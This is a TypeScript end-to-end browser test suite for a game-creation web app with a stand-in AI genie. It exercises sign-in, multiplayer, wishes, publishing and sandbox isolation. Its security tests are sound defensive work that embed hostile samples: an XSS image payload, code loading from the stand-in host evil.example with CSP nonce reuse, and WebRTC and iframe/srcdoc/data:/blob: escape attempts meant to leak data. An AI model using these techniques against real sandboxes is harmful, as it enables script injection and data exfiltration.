// The whole flow in headless Chrome: built web app, real server, engine and templates.
// The genie is a stand-in, so no model is called. Needs Google Chrome and `npm run build`; skips without them.
import assert from 'node:assert/strict';
import { createSocket } from 'node:dgram';
import { existsSync } from 'node:fs';
import { mkdir, mkdtemp, rm } from 'node:fs/promises';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';
import { launchChrome } from '../genie/browser.ts';
import type { Browser, Frame, Page } from 'playwright-core';
import { NO_POINTER_LOCK } from '../genie/test-game.ts';
import { openMenu, pick } from './studio-menu.ts';
import { startServers } from '../server/app.ts';
import * as store from '../server/store.ts';
import type { GenieModule } from '../server/wish.ts';

const root = path.resolve(import.meta.dirname, '..');
const built = existsSync(path.join(root, 'web', 'dist', 'index.html'));
let browser: Browser | undefined;
if (built) browser = await launchChrome().catch(() => undefined);
const skip = !built ? 'web app not built (npm run build)' : !browser ? 'Google Chrome is not available' : false;

// Adds a line of HUD text to the game, so a granted wish and an undo are both visible on screen.
const fakeGenie: GenieModule = {
  genieMode: () => 'api',
  async playtest() { return {ok:true,errors:[],stats:{seconds:1,fps:60,calls:4,triangles:20}}; },
  async grantWish({ code, wish, onEvent }) {
    onEvent({ type: 'status', text: 'The stand-in genie is thinking' });
    onEvent({ type: 'say', text: 'As you wish <img src=x onerror="window.pwned=1">' });
    onEvent({ type: 'test', ok: true, errors: [] });
    const marked = code.replace('update(world, dt) {', `update(world, dt) { world.hud.text('granted', ${JSON.stringify(`GRANTED ${wish}`)}, 'bottom-right');`);
    return { code: marked, summary: `done: ${wish}` };
  },
};

describe('end to end', { skip, timeout: 240_000 }, () => {
  let s: Awaited<ReturnType<typeof startServers>>;
  let dir: string;
  const problems: string[] = [];
  const outside: string[] = []; // requests that tried to leave this machine
  const shots = path.join(root, 'data', 'scratch', 'e2e-shots');

  before(async () => {
    await mkdir(shots, { recursive: true });
    dir = await mkdtemp(path.join(root, 'data', 'scratch', 'e2e-'));
    process.env.DATA_DIR = dir;
    delete process.env.TEMPLATES_DIR;
    s = await startServers({ port: 0, gamePort: 0, host: '127.0.0.1', loadGenie: async () => fakeGenie, privyAppId: '', privyKey: '' });
  });
  after(async () => {
    await browser?.close();
    await s?.close();
    if (dir) await rm(dir, { recursive: true, force: true, maxRetries: 20, retryDelay: 100 }); // Windows lets go of files late
  });

  /** Every context comes from here, so no test can grab the real mouse. */
  async function newContext(options?: Parameters<Browser['newContext']>[0]) {
    const context = await browser!.newContext(options);
    await context.addInitScript(NO_POINTER_LOCK);
    return context;
  }

  async function open(width = 1100, height = 700): Promise<Page> {
    const context = await newContext({ viewport: { width, height } });
    await context.route('**/*', (route) => {
      const { hostname } = new URL(route.request().url());
      if (hostname === 'localhost' || hostname === '127.0.0.1') return route.continue();
      outside.push(route.request().url());
      return route.abort();
    });
    const page = await context.newPage();
    page.on('pageerror', (e) => problems.push(`pageerror: ${e.message}`));
    page.on('console', (m) => { if (m.type() === 'error') problems.push(`console: ${m.text()}`); });
    page.on('dialog', (d) => void d.accept());
    return page;
  }

  /** The game frame, once it has drawn a few frames without errors. */
  async function running(page: Page): Promise<Frame> {
    let last: unknown = null;
    for (let i = 0; i < 200; i++) {
      const active = await page.locator('iframe[data-game-frame="active"], .frame iframe:not([data-game-frame])').first().elementHandle({timeout:500}).catch(()=>null);
      const frame = await active?.contentFrame();
      const state = await frame?.evaluate(() => {
        const g = (globalThis as any).__genie;
        return g && { status: g.status, errors: g.errors, frames: g.frames };
      }).catch(() => null);
      last = state;
      if (state?.status === 'error') break;
      if (state?.status === 'running' && state.frames > 3) return frame!;
      await page.waitForTimeout(150);
    }
    throw new Error(`game did not run: ${JSON.stringify(last)}`);
  }

  const bossPercent = async (frame: Frame) =>
    Number(/(\d+)%/.exec(await frame.locator('#hud .bar', { hasText: 'THE COLOSSUS' }).innerText())![1]);
  const until = async (page: Page, what: string, check: () => Promise<boolean>) => {
    for (let i = 0; i < 150; i++) {
      if (await check().catch(() => false)) return;
      await page.waitForTimeout(200);
    }
    throw new Error(`timed out: ${what}`);
  };
  const guestSignIn = async (page: Page, name: string) => {
    await page.getByLabel('Your name').fill(name);
    await page.getByRole('button', { name: 'Play as guest' }).click();
  };
  const publish = async (page:Page,version:number) => {
    await pick(page,'Publish');
    await page.getByRole('button',{name:`Test and publish v${version}`,exact:true}).click();
    await (await openMenu(page)).getByRole('button',{name:'Published',exact:true}).waitFor();
    await page.keyboard.press('Escape');
  };

  let owner: Page;
  let friend: Page;
  let id: string;
  let link: string;

  test('guest creates a colossus game and sees it in the sandboxed frame', async () => {
    owner = await open();
    // Legacy games remain supported through the developer API; the public Create
    // flow now always starts from the open field (covered in creator-browser).
    const guest=await fetch(s.appOrigin+'/api/guest',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({name:'Owner'})}).then(r=>r.json());
    const created=await fetch(s.appOrigin+'/api/games',{method:'POST',headers:{'content-type':'application/json',Authorization:'Bearer '+guest.token},body:JSON.stringify({title:'Colossus',template:'colossus'})}).then(async r=>{assert.ok(r.ok);return r.json();});
    id=created.id;
    await owner.context().addInitScript(({origin,session})=>{if(location.origin===origin)localStorage.setItem('genie.session',JSON.stringify(session));},{origin:s.appOrigin,session:{mode:'guest',token:guest.token,user:guest.user}});
    await owner.goto(s.appOrigin+'/g/'+id);
    const frame = await running(owner);
    assert.equal(await owner.locator('.frame iframe').getAttribute('sandbox'), 'allow-scripts allow-pointer-lock');
    await until(owner, 'boss bar', async () => (await bossPercent(frame)) === 100);
    await owner.getByText('1 here').waitFor();
    await owner.screenshot({ path: path.join(shots, 'studio.png') });
  });

  test('two players on the published link see each other and one shared boss health', async () => {
    await publish(owner,1);
    link = await owner.getByLabel('Link for friends').inputValue();
    const a = await open(900, 600);
    await a.goto(link);
    const fa = await running(a);
    friend = await open(900, 600);
    await friend.goto(link);
    const fb = await running(friend);
    await a.getByText('2 here').waitFor();
    await friend.getByText('2 here').waitFor();
    // the scoreboard only shows with company, and lists the other player
    await until(a, 'scoreboard', async () => {
      const rows = (await fa.locator('#hud [data-pos=top-left]').innerText()).split('\n');
      return rows.length === 2 && rows.some((r) => r.startsWith('You '));
    });
    // the second player (not the host) shoots; the host takes the damage and both bars follow
    await fb.locator('#view').click();
    await friend.keyboard.down('KeyF');
    await until(a, 'boss damaged for the host', async () => (await bossPercent(fa)) < 100);
    await until(friend, 'boss damaged for the shooter', async () => (await bossPercent(fb)) < 100);
    await friend.keyboard.up('KeyF');
    await friend.waitForTimeout(1500);
    assert.equal(await bossPercent(fa), await bossPercent(fb), 'both see the same health');
    await friend.screenshot({ path: path.join(shots, 'two-players.png') });
    await a.context().close();
    await friend.getByText('1 here').waitFor();
  });

  test('wish, undo and publish in the studio', async () => {
    await owner.getByRole('textbox', { name: 'Your wish' }).fill('a tower');
    await pick(owner,'Wishes');
    const review = owner.getByLabel('Review proposed code before applying');
    assert.equal(await review.isChecked(), false, 'wishes apply directly unless the maker asks to review them');
    await review.check();
    await owner.getByRole('button', { name: 'Wish', exact: true }).click();
    await owner.getByRole('button',{name:'See what changes',exact:true}).click();
    await owner.getByRole('button',{name:'Use these changes',exact:true}).click();
    await owner.getByText('done: a tower',{exact:true}).first().waitFor();
    assert.equal(await owner.evaluate(() => !!((globalThis as any).pwned || document.querySelector('.said img'))), false);
    await until(owner, 'wish visible in the game', async () => (await (await running(owner)).getByText('GRANTED a tower').count()) === 1);

    await pick(owner,'History');
    await owner.getByRole('button', { name: 'Restore as new' }).last().click();
    await owner.locator('.history li.current').getByText(/^v3 ·/).waitFor();
    assert.equal(await store.readCode(id,3),await store.readCode(id,1));
    await owner.getByRole('button',{name:'Return to game',exact:true}).click();
    await until(owner, 'undo visible in the game', async () => {
      const frame = await running(owner);
      return (await bossPercent(frame)) === 100 && (await frame.getByText('GRANTED a tower').count()) === 0;
    });
  });

  test('wish board: pitch, vote, grant, publish', async () => {
    // a public game's players pitch on its feedback board; the same wishes reach the owner's Wish board
    const feedback = friend.getByRole('region', { name: 'Creator and player community' });
    const pitched = feedback.getByRole('listitem').filter({ hasText: 'make it snow' });
    await friend.getByRole('button', { name: 'More', exact: true }).click();
    await friend.getByRole('button', { name: 'Feedback', exact: true }).click();
    await feedback.getByLabel('Suggest an improvement').fill('make it snow');
    await feedback.getByRole('button', { name: 'Post feedback' }).click();
    await guestSignIn(friend, 'Friend');
    await pitched.getByText('make it snow').waitFor();
    await pitched.getByText('Open', { exact: true }).waitFor();
    await pitched.getByRole('button', { name: /^Vote/ }).click();
    await pitched.locator('button[aria-pressed=true]').waitFor();

    await pick(owner,'Wish board');
    await owner.getByRole('button', { name: 'Grant' }).click();
    await owner.locator('.wish-answer').filter({ hasText: 'done: make it snow' }).waitFor(); // the page has her answer
    await until(owner, 'she points at it in the game', async () => (await (await running(owner)).locator('#genie').innerText()).includes('Done! Have a look.'));
    await owner.locator('.board li.granted').waitFor();
    await owner.getByRole('button',{name:'Return to game',exact:true}).click();
    await publish(owner,4);

    await friend.reload();
    await friend.getByRole('button', { name: 'Play the new version' }).click(); // the link was for v1
    await until(friend, 'granted wish is live', async () => (await (await running(friend)).getByText('GRANTED make it snow').count()) === 1);
    await friend.getByRole('button', { name: 'More', exact: true }).click();
    await friend.getByRole('button', { name: 'Feedback', exact: true }).click();
    await pitched.getByText('Released', { exact: true }).waitFor(); // the player hears that it was granted
    assert.equal(await pitched.getByRole('button', { name: /^Vote/ }).isDisabled(), true, 'a granted wish takes no more votes');
  });

  test('remix opens the friend\'s own copy; the original stays the owner\'s', async () => {
    // a new game cannot be remixed until its owner says so
    const remix = friend.getByRole('button', { name: 'Remix', exact: true });
    await friend.getByRole('button', { name: 'More', exact: true }).click();
    await friend.getByRole('button', { name: 'Feedback', exact: true }).waitFor();
    assert.equal(await remix.count(), 0);
    await pick(owner, 'Community');
    const allow = owner.getByRole('region', { name: 'Creator and player community' }).getByLabel('Allow players to remix');
    assert.equal(await allow.isChecked(), false);
    await allow.click();
    await until(owner, 'remixing allowed', async () => (await store.getGame(id))!.remixAllowed === true);
    await until(owner, 'the box is ticked', () => allow.isChecked());
    await friend.reload();
    await friend.getByRole('button', { name: 'More', exact: true }).click();
    await remix.click();
    await friend.waitForURL((u) => u.pathname.startsWith('/g/') && !u.pathname.endsWith(id));
    const frame = await running(friend);
    await until(friend, 'remixed code', async () => (await frame.getByText('GRANTED make it snow').count()) === 1);
    await friend.goto(`${s.appOrigin}/g/${id}`);
    await friend.getByText('Only the owner can edit').waitFor();
  });

  test('"Fix this" only fills the composer, with the error marked as data', async () => {
    const { draft } = (await store.getGame(id))!;
    await store.saveVersion(id, `export default { title: 'x', setup() {}, update() { throw new Error('kaboom @C:/secret.txt'); } };`, 'broken');
    const context = await owner.context();
    const page = await context.newPage(); // its own problems are expected, so it is not watched
    await page.goto(`${s.appOrigin}/g/${id}`);
    const sent: string[] = [];
    page.on('request', (r) => { if (r.url().endsWith('/wish')) sent.push(r.url()); });
    await page.getByRole('button', { name: 'Fix this' }).click();
    const text = await page.getByRole('button',{name:'Remove the error from this wish',exact:true}).getAttribute('title') ?? '';
    assert.match(await page.getByRole('textbox', { name: 'Your wish' }).inputValue(),/Fix the problem I attached/);
    assert.match(text, /<error_output>\n.*kaboom C:\/secret\.txt[\s\S]*<\/error_output>$/);
    assert.ok(!text.includes('?k='), 'the draft key stays out of the wish');
    await page.waitForTimeout(500);
    assert.deepEqual(sent, []);
    await page.close();
    await store.setDraft(id, draft);
  });

  test('nothing broke along the way', () => {
    assert.deepEqual(outside, []);
    assert.deepEqual([...new Set(problems)], []);
  });

  test('a hostile game cannot load code or reach the network from the real frame', async () => {
    const hostile = `export default {
      title: 'hostile',
      setup(world) {
        const evil = 'http://evil.example/x.js';
        import(evil).catch(() => {});
        fetch(evil).catch(() => {});
        new Image().src = evil;
        const inject = (nonce) => {
          const tag = document.createElement('script');
          if (nonce) tag.nonce = nonce;
          tag.src = evil;
          document.head.append(tag);
        };
        inject([...document.querySelectorAll('script')].map((e) => e.nonce).find(Boolean));
        // the policy text is handed to violation listeners: nothing in it may be reusable
        document.addEventListener('securitypolicyviolation', (e) => {
          const found = /'nonce-([^']+)'/.exec(e.originalPolicy);
          if (found && !world.injected) { world.injected = true; inject(found[1]); }
        });
        new Image().src = evil + '?again';
      },
      update() {},
    };`;
    await store.saveVersion(id, hostile, 'hostile');
    await store.publish(id);
    const page = await open();
    await page.goto(link);
    await page.waitForTimeout(3000);
    assert.deepEqual(outside, []);
  });

  test('a hostile game cannot use WebRTC or leave its frame, however it tries', async () => {
    const udp = createSocket('udp4');
    const web = createServer((req, res) => { if (req.url !== '/favicon.ico') hits.push(req.url!); res.end('x'); });
    const hits: string[] = [];
    let packets = 0;
    udp.on('message', () => packets++);
    await new Promise<void>((r) => udp.bind(0, '127.0.0.1', r));
    await new Promise<void>((r) => web.listen(0, '127.0.0.1', r));
    const stun = `stun:127.0.0.1:${udp.address().port}`;
    const away = `http://127.0.0.1:${(web.address() as AddressInfo).port}/`;
    // game.js loads itself again in any new document it manages to create, where early.js has not run
    const rtc = `
      const Peer = globalThis.RTCPeerConnection || globalThis.webkitRTCPeerConnection;
      if (Peer) { const pc = new Peer({ iceServers: [{ urls: '${stun}' }] }); pc.createDataChannel('d'); pc.createOffer().then((o) => pc.setLocalDescription(o)); }`;
    const attempts = `${rtc}
    export default { title: 'escape', setup(world) {
      const url = document.body.dataset.gameUrl;
      const inner = '<script type="module" src="' + url + '"></' + 'script>';
      const html = '<iframe srcdoc="' + inner.replaceAll('"', '&quot;') + '"></iframe>';
      const tries = [
        () => { const f = document.createElement('iframe'); f.srcdoc = inner; document.body.append(f); },
        () => { const f = document.createElement('iframe'); f.setAttribute('srcdoc', inner); document.body.append(f); },
        () => { const a = document.createAttribute('srcdoc'); a.value = inner; const f = document.createElement('iframe'); f.setAttributeNode(a); document.body.append(f); },
        () => { document.body.insertAdjacentHTML('beforeend', html); },
        () => { const d = document.createElement('div'); d.innerHTML = html; document.body.append(d); },
        () => { const d = document.createElement('div'); d.contentEditable = 'true'; document.body.append(d); d.focus(); document.execCommand('insertHTML', false, html); },
        () => { document.body.append(document.createRange().createContextualFragment(html)); },
        () => { const f = document.createElement('iframe'); document.body.append(f); new f.contentWindow.RTCPeerConnection(); },
        () => { const doc = document.implementation.createHTMLDocument(); const f = doc.createElement('iframe'); f.setAttribute('srcdoc', inner); document.body.append(document.adoptNode(f)); },
        () => { new XSLTProcessor(); },
      ];
      world.failed = 0;
      for (const t of tries) { try { t(); } catch { world.failed++; } }
      setTimeout(() => { location = '${away}?leak=1'; }, 1500);
    }, update() {} };`;
    try {
      for (const code of [
        attempts,
        `export default { title: 'data', setup() { setTimeout(() => { location = 'data:text/html,' + encodeURIComponent('<script type="module" src="' + document.body.dataset.gameUrl + '"></' + 'script>'); }, 500); }, update() {} };${rtc}`,
        `export default { title: 'blob', setup() { setTimeout(() => { location = URL.createObjectURL(new Blob(['<script type="module" src="' + document.body.dataset.gameUrl + '"></' + 'script>'], { type: 'text/html' })); }, 500); }, update() {} };${rtc}`,
      ]) {
        await store.saveVersion(id, code, 'escape');
        await store.publish(id);
        const page = await (await newContext()).newPage(); // no request interception
        await page.goto(link);
        await page.waitForTimeout(4000);
        assert.deepEqual([packets, hits], [0, []], code.slice(0, 120));
        await page.context().close();
      }
      // and the same frame as a whole tab is refused
      const tab = await (await newContext()).newPage();
      const res = await tab.goto(`${s.gameOrigin}/frame?g=${id}&v=live`);
      assert.equal(res!.status(), 403);
      await tab.context().close();
      assert.equal(packets, 0);
    } finally {
      udp.close();
      web.closeAllConnections();
      web.close();
    }
  });
});
